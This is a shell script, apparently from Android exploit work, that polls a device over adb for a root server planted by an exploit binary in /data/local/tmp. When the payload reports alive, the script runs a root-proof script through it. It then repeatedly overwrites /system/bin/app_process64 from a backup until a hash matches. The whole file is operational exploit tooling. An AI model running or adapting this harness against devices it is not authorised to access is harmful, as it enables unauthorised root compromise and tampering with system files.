#!/bin/sh
# HOST-side aggressive poller: catches the root server within seconds,
# survives transient adbd drops (reconnect), does proof + restore on hit.
A="/home/leone/platform-tools/adb -s YOUR_DEVICE_SERIAL"
D=/data/local/tmp
echo "poller start: $(date +%H:%M:%S)"
n=0
while [ $n -lt 400 ]; do
  st=$($A get-state 2>/dev/null)
  if [ "$st" != "device" ]; then
    $A reconnect >/dev/null 2>&1
    sleep 2
    n=$((n+1)); continue
  fi
  R=$(timeout 10 $A shell "$D/u466 sockprobe" 2>/dev/null | tr -d "\r")
  case "$R" in
    *PAYLOAD*ALIVE*)
      echo "HIT at $(date +%H:%M:%S) after $n polls"
      echo "=== ROOT PROOF ==="
      timeout 60 $A shell "cat $D/verify_root.sh | $D/u466 connect" 2>&1
      echo "=== restore app64 ==="
      m=0
      while [ $m -lt 8 ]; do
        m=$((m+1))
        timeout 60 $A shell "$D/u466 dwrap /system/bin/app_process64 $D/.a64.rst 0" >/dev/null 2>&1
        s=$(timeout 30 $A shell "sha256sum /system/bin/app_process64 | cut -c1-8" 2>/dev/null | tr -d "\r")
        [ "$s" = "0ca25e6a" ] && { echo RESTORED_OK; break; }
        echo "restore try$m: $s"
      done
      echo "poller done: SUCCESS"
      exit 0
      ;;
  esac
  n=$((n+1))
  sleep 3
done
echo "poller: NO_HIT after $n polls ($(date +%H:%M:%S))"
exit 1
